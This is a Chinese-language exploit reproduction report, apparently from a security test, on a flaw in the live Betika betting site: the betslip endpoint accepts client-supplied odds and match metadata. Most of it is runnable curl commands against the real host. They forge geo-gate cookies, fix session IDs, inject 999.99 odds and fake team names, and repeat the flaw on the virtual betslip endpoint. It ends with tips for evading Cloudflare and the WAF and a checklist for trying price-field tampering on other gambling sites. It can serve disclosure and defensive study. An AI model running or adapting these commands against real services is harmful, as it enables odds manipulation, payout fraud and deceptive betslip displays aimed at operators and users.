# Betika /lite/{locale} betslip/add —— 服务端信任客户端 odd_value（投注单赔率/赛事元数据可任意指定）

## 0. 一句话
投注单接口不按 match_id 回查赛事赔率库，直接采信客户端 POST 的 `odd_value`（以及 home/away/oddtype/special_bet_value），
`total_odds` 由该客户端值计算，并原样渲染到 `/lite/{locale}/betslip` 页面。匿名可用。

## 1. 前置条件
- 目标：`https://<HOST>/lite/<locale>/`（本例 HOST=www.betika.com，locale=en-ke；同套代码在 en-gh / en-ug 等多市场）。
- 地域门禁只需客户端 cookie（服务端按 cookie 而非 IP 判地域）：
  `btk-geo-country=KE; btk-lang-cn=en-ke; btkckie=1`
  缺这三个 cookie 只会拿到 ~6443B 的中立封锁页（判定基线的关键）。
- 自造任意 `PHPSESSID` 即被服务端采纳（会话固定在 `finding 5758` / kb 条目 `betika-lite-geo-cookie-bypass-and-phpsessid-fixation`）。
  因为投注单存在 **服务端 session**，所以「add 之后取页面」必须复用同一个 PHPSESSID，否则看不到条目。
- 浏览器 UA（过 Cloudflare）；本机有系统代理时建议 `--noproxy '*'` 复测一次以排除代理改写。
- 需要至少一个真实存在的 `match_id` / `parent_match_id`（从公开赛事列表页或赛程接口取，无需登录）。

## 2. 最小复现（4 步）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36'
B='https://www.betika.com'
CK='btk-geo-country=KE; btk-lang-cn=en-ke; btkckie=1; PHPSESSID=EEEEEEEEEEEEEEEEEEEEEEEEEE'
MID=11898836          # 换成当前实存的公开 match_id
PMID=73686224

# ① 把客户端赔率写进会话投注单
curl -sk -A "$UA" -b "$CK" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "match_id=$MID&parent_match_id=$PMID&sub_type_id=1&pos=1&odd_value=999.99" \
  "$B/lite/en-ke/betslip/add"
# 期望 HTTP/2 201
# {"status":1,"total_odds":999.99,"total":1,
#  "betslip":{"11898836":{"match_id":"11898836","odd_value":"999.99","bet_type":"prematch",...}}}

# ② 同会话取页面，赔率出现在用户实际看到的投注单里
curl -sk -A "$UA" -b "$CK" "$B/lite/en-ke/betslip" -o slip.html
# 期望 200、~210KB；grep 11898836 命中 1 次、999.99 命中 7 次
grep -c 11898836 slip.html; grep -c 999.99 slip.html
```

## 3. 赛事元数据同样客户端化（完整客户端形状载荷）
参数名取自前端 `betslip.min.js` 的 `addBet()`，即浏览器真实会发的字段全集：
```bash
curl -sk -A "$UA" \
  -b 'btk-geo-country=KE; btk-lang-cn=en-ke; btkckie=1; PHPSESSID=V0000000000000000000000001' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'match_id=11898836&sub_type_id=1&odd_key=1&custom=EVILPICK&special_bet_value=SBV99&bet_type=live&home=EVILHOME&away=EVILAWAY&odd_value=999.99&oddtype=EVILTYPE&parentmatchid=73686224&pos=1' \
  "$B/lite/en-ke/betslip/add"
# 201；会话 entry 存 home_team="EVILHOME"/away_team="EVILAWAY"/
# odd_type="EVILTYPE"/special_bet_value="SBV99"/odd_value="999.99"，total_odds=999.99
# /lite/en-ke/betslip 页面渲染 EVILHOME ×2、999.99 ×5
```
注意参数名差异：add 端接受 `parentmatchid`（无下划线）与 `parent_match_id` 两种写法，后者在最小复现里用。

## 4. virtual betslip 同缺陷
```bash
curl -sk -A "$UA" \
  -b 'btk-geo-country=KE; btk-lang-cn=en-ke; btkckie=1; PHPSESSID=W0000000000000000000000001' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'parent_virtual_id=V999&odd_value=999.99&sub_type_id=1&pos=1' \
  "$B/lite/en-ke/virtualbetslip/add"
# 201 {"status":1,"total_odds":999.99,"total":999.99,"virtualsCount":1,
#      "betslip":{"V999":{"parent_virtual_id":"V999","odd_value":"999.99"}}}
# GET /lite/en-ke/virtualbetslip 同会话 → 渲染 V999 与 999.99 ×5
```
`parent_virtual_id` 也是自造键（V999 并不存在于赛事库），说明整个 virtual 赛事维度都是客户端给的。

## 5. 判据 / 阴性对照（区分「真的吃了参数」和「碰巧有值」）
| 动作 | 结果 | 结论 |
|---|---|---|
| `odd_value=999.99` | `total_odds:999.99`、entry `odd_value:"999.99"` | 服务端直接采用客户端值 |
| 不带 `odd_value` | `total_odds:0`、`odd_value:null` | 无服务端自动取价回填 |
| 短名 `od=` / `odd=` / `v=` / `r=` / `ra=7.77` | `total_odds:0`、`odd_value:null` | 只有精确参数名 `odd_value` 被绑定（排除「任意字段都被吃」的误判） |
| 同会话 GET /betslip | 页面含 match_id 与该赔率串 | 缺陷不止停留在 API JSON，已进入渲染层 |

判据三件套：**201 + total_odds 等于提交值 + 页面渲染命中**。三条同时成立才算坐实。

## 6. 失败常见原因
1. 只有 ~6443B 页面 → 地域 cookie 没带全（三个都必须带，注意 `btkckie=1`）。
2. 403 / Cloudflare 挑战页 → UA 不是浏览器 UA，或路径 locale 前缀不对（其它前缀常被 WAF 拦）。
3. add 返回 201 但 GET /betslip 里没有条目 → PHPSESSID 换了（会话是服务端侧的，必须复用同一 cookie）。
4. 201 但 `total_odds:0` → 参数名/赛事 id 不对：`odd_value` 拼写、`match_id` 是否实存、`sub_type_id`/`pos` 是否与之匹配。
5. 想验证「结算是否重新校验赔率」时注意边界：不要真实投注、不要提交 stake/amount 到写接口；本条的已证影响止于「会话投注单内赔率与赛事信息可被客户端任意指定并渲染」。

## 7. 影响评估口径
- 已证：匿名用户在会话投注单内可指定任意赔率（999.99）与任意队名/投注项类型，页面照常渲染。
- 未证：下单结算阶段是否按赛事库重算赔率。若下单直接复用会话内 `odd_value`，则升级为赔率篡改/超额兑付（critical 级资金面）；
  若结算重算，则影响限于「投注单展示被操控」（可用于社工/钓鱼展示、下单前价格误导、UI 层欺骗）。
- 定级建议：无结算证据时按 medium 收口，并在报告里明确写出「结算环节未验证」这一边界。

## 8. 同类目标复用要点
任何竞彩/博彩类站点的 `betslip/add`、`betslip/addMultiple`、`virtualbetslip/add`、`cart/add` 都是同一类面：
先从前端 bundle 里抠出真实参数名（避免被服务端白名单挡在门外），再逐个把「价格类字段」（odd_value / price / amount / total_odds）
替换成离谱值，看响应里的总计字段是否跟着变、再看渲染页是否跟随。响应里的总计等于提交值，就是服务端采信客户端价。